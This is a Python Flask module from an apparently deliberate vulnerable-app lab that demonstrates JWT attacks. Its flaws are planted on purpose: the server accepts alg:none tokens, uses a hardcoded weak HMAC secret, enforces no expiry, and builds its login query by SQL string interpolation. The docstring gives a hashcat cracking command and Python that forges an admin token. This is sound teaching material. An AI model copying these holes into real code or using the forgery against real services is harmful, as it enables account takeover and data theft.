"""
modules/vulnerable_app_modules/jwt_attacks.py
VULNERABILITY: JWT Vulnerabilities — A02:2021
  - Weak HMAC secret ('weakjwtsecret') — brute-forceable with hashcat
  - Server trusts alg header from token — alg:none accepted (no signature)
  - No expiry enforced
EXPLOIT 1 — brute-force secret:
  hashcat -a 0 -m 16500 token.txt rockyou.txt
EXPLOIT 2 — alg:none bypass:
  import base64, json
  h = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
  p = base64.urlsafe_b64encode(json.dumps({"user":"admin","role":"admin","id":1}).encode()).rstrip(b'=').decode()
  token = f"{h}.{p}."   # empty signature — accepted!
"""
import json, base64, hmac as _hmac, time, sqlite3
from flask import Blueprint, request, session, render_template, redirect, url_for, current_app

jwt_bp = Blueprint('jwt_attacks', __name__)


def _b64url_encode(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def _b64url_decode(s):
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

def create_jwt(payload, secret='weakjwtsecret'):
    header = _b64url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}))
    body   = _b64url_encode(json.dumps(payload))
    sig    = _b64url_encode(_hmac.new(secret.encode(), f"{header}.{body}".encode(), 'sha256').digest())
    return f"{header}.{body}.{sig}"

def verify_jwt(token):
    """VULNERABILITY: Accepts alg:none — signature skipped entirely."""
    try:
        parts = token.split('.')
        if len(parts) != 3: return None, "Invalid token format"
        header  = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        if header.get('alg', '').lower() == 'none':
            # !! VULNERABLE !! — no signature check when alg=none
            return payload, None
        secret  = 'weakjwtsecret'
        sig     = _b64url_encode(_hmac.new(secret.encode(), f"{parts[0]}.{parts[1]}".encode(), 'sha256').digest())
        if parts[2] != sig:
            return None, "Invalid signature"
        return payload, None
    except Exception as e:
        return None, str(e)


@jwt_bp.route('/jwt-login', methods=['GET', 'POST'])
def jwt_login():
    token = None; error = None
    if request.method == 'POST':
        username = request.form.get('username', '')
        password = request.form.get('password', '')
        conn = sqlite3.connect(current_app.config['VULN_DB'])
        conn.row_factory = sqlite3.Row
        # !! VULNERABLE !! — also has SQLi
        query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
        try:
            user = conn.execute(query).fetchone()
        except: user = None
        conn.close()
        if user:
            payload = {'user': username, 'role': user['role'],
                       'id': user['id'], 'exp': int(time.time()) + 3600}
            token = create_jwt(payload)
            session['jwt_token'] = token
        else:
            error = "Invalid credentials"
    existing = session.get('jwt_token')
    return render_template('vulnerable/jwt_lab.html', token=token or existing, error=error)


@jwt_bp.route('/jwt-verify', methods=['POST'])
def jwt_verify():
    token   = request.form.get('token', '')
    payload, err = verify_jwt(token)
    return render_template('vulnerable/jwt_lab.html', token=token,
                           verified_payload=payload, verify_error=err)


@jwt_bp.route('/jwt-admin')
def jwt_admin():
    token   = request.args.get('token') or session.get('jwt_token', '')
    payload, err = verify_jwt(token)
    if err or not payload:
        return render_template('vulnerable/error.html', msg=f"JWT Error: {err}"), 401
    if payload.get('role') != 'admin':
        return render_template('vulnerable/error.html', msg="Not admin — try forging the JWT!"), 403
    conn = sqlite3.connect(current_app.config['VULN_DB'])
    conn.row_factory = sqlite3.Row
    users = conn.execute("SELECT * FROM users").fetchall()
    conn.close()
    return render_template('vulnerable/jwt_admin.html', payload=payload, users=users, token=token)
